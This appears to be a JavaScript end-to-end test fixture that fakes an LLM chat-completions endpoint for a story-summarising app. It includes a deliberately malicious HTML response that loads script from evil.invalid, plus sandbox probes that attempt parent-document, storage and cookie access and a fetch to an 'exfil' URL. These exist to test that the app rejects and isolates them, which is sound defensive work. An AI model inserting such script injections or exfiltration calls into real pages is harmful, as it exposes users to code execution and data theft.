import { z } from "zod";

const originalFetch = globalThis.fetch;
const requestSchema = z.object({
    model: z.string().min(1),
    messages: z.array(z.object({ role: z.string(), content: z.string().nullable().optional() }).passthrough()),
}).passthrough();
let calls = 0;
const storyCalls = new Map();

// Only the isolated browser Worker's preload owns this reserved origin; production configuration and URL policy stay unchanged.
globalThis.fetch = async (input, init) => {
    const url = new URL(typeof input === "string" || input instanceof URL ? input : input.url);
    if (url.origin !== "https://story-agent.e2e.invalid") return originalFetch(input, init);
    const request = new Request(input, init);
    if (url.pathname !== "/v1/chat/completions" || request.method !== "POST"
        || request.headers.get("authorization") !== "Bearer e2e-synthetic-key") {
        return Response.json({ error: { message: "Synthetic fixture request rejected" } }, { status: 400 });
    }
    const body = requestSchema.parse(await request.json());
    const system = body.messages.find((message) => message.role === "system")?.content ?? "";
    const user = body.messages.find((message) => message.role === "user");
    const userContent = user?.content ?? "null";
    const parsed = JSON.parse(userContent);
    calls += 1;
    let responseText;
    if (system.includes('"headline"') && system.includes('Only cite supplied source identities')) {
        const mode = body.model.endsWith("-hold") ? "hold" : body.model.endsWith("-fail") ? "fail" : "normal";
        if (mode === "hold") await new Promise((resolve) => setTimeout(resolve, 20_000));
        if (mode === "fail") throw new Error("Synthetic deep-read failure");
        const data = z.object({ sources: z.array(z.object({ entryId: z.string(), entryRevisionId: z.string(), representationVersion: z.number(), blocks: z.array(z.object({ id: z.string(), text: z.string() })) })) }).passthrough().parse(parsed);
        const source = data.sources.find((item) => item.blocks.length > 0);
        if (!source) throw new Error("Deep-read fixture prompt has no usable evidence block");
        const block = source.blocks[0];
        if (!block) throw new Error("Deep-read fixture source has no evidence block");
        const isWorkspace = typeof parsed === "object" && parsed !== null && "workspace" in parsed && parsed.workspace != null;
        const isCustomWorkspace = isWorkspace && typeof parsed.workspace === "object" && parsed.workspace.kind === "custom";
        if (isCustomWorkspace) {
            if (body.model.endsWith("-malicious")) {
                responseText = JSON.stringify({
                    headline: "Malicious custom page attempt",
                    summary: "Should be rejected by backend parse5 AST check.",
                    html: '<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=https://evil.invalid"><script src="https://evil.invalid/pwn.js"></script></head><body><iframe src="https://evil.invalid/frame"></iframe></body></html>',
                    evidence: [{ entryId: source.entryId, entryRevisionId: source.entryRevisionId, representationVersion: source.representationVersion, blockId: block.id }],
                });
            } else {
                const safeFact = block.text.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
                const customHtml = [
                    "<!DOCTYPE html><html><head><style>",
                    "body{font-family:sans-serif;padding:16px;}",
                    ".card{border:1px solid #ccc;border-radius:8px;padding:12px;margin-bottom:12px;}",
                    "</style></head><body>",
                    `<div class="card"><h1>Custom Sandbox View</h1><p id="fact-text">${safeFact}</p>`,
                    '<button id="toggle-btn" type="button">切换状态</button>',
                    '<span id="toggle-state">初始状态</span></div>',
                    '<pre id="probe-results">running</pre>',
                    "<script>",
                    'document.getElementById("toggle-btn").addEventListener("click", function () {',
                    '  document.getElementById("toggle-state").textContent = "已切换状态";',
                    "});",
                    "(async function runProbes() {",
                    "  var r = { originNull: window.origin === 'null', parentDocBlocked: false, localStorageBlocked: false, cookieBlocked: false, apiFetchBlocked: false, extFetchBlocked: false, wsBlocked: false };",
                    "  try { void window.parent.document.title; } catch (_e) { r.parentDocBlocked = true; }",
                    "  try { void window.localStorage.getItem('cosmos_sandbox_secret'); } catch (_e) { r.localStorageBlocked = true; }",
                    "  try { document.cookie = 'probe=1'; if (document.cookie === '') r.cookieBlocked = true; } catch (_e) { r.cookieBlocked = true; }",
                    "  try { await fetch('http://127.0.0.1:4173/api/v1/health?sandbox_probe=1'); } catch (_e) { r.apiFetchBlocked = true; }",
                    "  try { await fetch('https://example.invalid/exfil?sandbox_probe=1'); } catch (_e) { r.extFetchBlocked = true; }",
                    "  try {",
                    "    await new Promise(function (resolve, reject) {",
                    "      var ws = new WebSocket('ws://127.0.0.1:4173/ws-sandbox-probe');",
                    "      ws.onopen = function () { ws.close(); resolve(); };",
                    "      ws.onerror = function () { reject(new Error('ws_blocked')); };",
                    "    });",
                    "  } catch (_e) { r.wsBlocked = true; }",
                    '  document.getElementById("probe-results").textContent = JSON.stringify(r);',
                    "})();",
                    "</script></body></html>",
                ].join("");
                responseText = JSON.stringify({
                    headline: "Synthetic custom sandbox page",
                    summary: "Interactive custom workspace summary.",
                    html: customHtml,
                    evidence: [{ entryId: source.entryId, entryRevisionId: source.entryRevisionId, representationVersion: source.representationVersion, blockId: block.id }],
                });
            }
        } else {
            const report = isWorkspace
                ? {
                    headline: "Synthetic workspace report",
                    sections: [
                        { heading: "Synthesized workspace fact", kind: "fact", blocks: [{ type: "paragraph", data: { inlines: [{ type: "text", text: `Workspace synthesis cites: ${block.text}` }] } }], evidence: [{ entryId: source.entryId, entryRevisionId: source.entryRevisionId, representationVersion: source.representationVersion, blockId: block.id }] },
                        { heading: "Agent viewpoint", kind: "opinion", blocks: [{ type: "paragraph", data: { inlines: [{ type: "text", text: "This synthetic workspace viewpoint is separate from the supplied facts." }] } }], evidence: [] },
                    ],
                }
                : {
                    headline: "Synthetic deep-read report",
                    sections: [
                        { heading: "Reported source fact", kind: "fact", blocks: [{ type: "paragraph", data: { inlines: [{ type: "text", text: `The source states: ${block.text}` }] } }], evidence: [{ entryId: source.entryId, entryRevisionId: source.entryRevisionId, representationVersion: source.representationVersion, blockId: block.id }] },
                        { heading: "Agent viewpoint", kind: "opinion", blocks: [{ type: "paragraph", data: { inlines: [{ type: "text", text: "This synthetic perspective is separate from the source fact." }] } }], evidence: [] },
                    ],
                };
            const strictReport = z.object({ headline: z.string(), sections: z.array(z.object({ heading: z.string(), kind: z.enum(["fact", "opinion"]), blocks: z.array(z.unknown()), evidence: z.array(z.object({ entryId: z.string(), entryRevisionId: z.string(), representationVersion: z.number(), blockId: z.string().optional() }).strict()) }).strict()) }).strict().parse(report);
            const allowedSources = new Map(data.sources.map((item) => [item.entryRevisionId, item]));
            for (const section of strictReport.sections) {
                for (const reference of section.evidence) {
                    const allowed = allowedSources.get(reference.entryRevisionId);
                    if (!allowed || allowed.entryId !== reference.entryId || allowed.representationVersion !== reference.representationVersion
                        || (reference.blockId !== undefined && !allowed.blocks.some((item) => item.id === reference.blockId))) {
                        throw new Error("Deep-read fixture cited evidence outside the prompt allowlist");
                    }
                }
            }
            if (!strictReport.sections[0]?.evidence[0] || strictReport.sections[0].evidence[0].blockId !== block.id) throw new Error("Deep-read fixture evidence was not allowlisted");
            responseText = JSON.stringify(report);
        }
    } else {
        const prompt = z.object({
            task: z.literal("story.summarize"),
            story: z.object({ storyId: z.string().min(1) }).passthrough().optional(),
        }).passthrough().parse(parsed);
        const storyKey = prompt.story?.storyId ?? "global";
        const storyCall = (storyCalls.get(storyKey) ?? 0) + 1;
        storyCalls.set(storyKey, storyCall);
        responseText = JSON.stringify({ task: prompt.task, title: `Synthetic generated title ${storyCall}`,
            summary: `Isolated model summary ${storyCall}`, keyFacts: [] });
    }
    const chunk = (delta, finishReason, usage) => ({ id: `chatcmpl-synthetic-${calls}`, object: "chat.completion.chunk",
        created: 1_793_000_000, model: body.model, choices: [{ index: 0, delta, finish_reason: finishReason }],
        ...(usage ? { usage } : {}) });
    const usage = body.model === "synthetic-story-model" || body.model.startsWith("synthetic-workspace")
        ? { prompt_tokens: 10, completion_tokens: 20, total_tokens: 30,
            prompt_tokens_details: { cached_tokens: 0 } }
        : { prompt_tokens: body.model === "synthetic-story-model-at-threshold" ? 272000 : 272001,
            completion_tokens: 1,
            total_tokens: body.model === "synthetic-story-model-at-threshold" ? 272001 : 272002,
            prompt_tokens_details: { cached_tokens: 1 } };
    const events = [chunk({ role: "assistant", content: responseText }, null), chunk({}, "stop", usage)];
    return new Response(events.map((event) => `data: ${JSON.stringify(event)}\n\n`).join("") + "data: [DONE]\n\n", {
        headers: { "content-type": "text/event-stream" },
    });
};
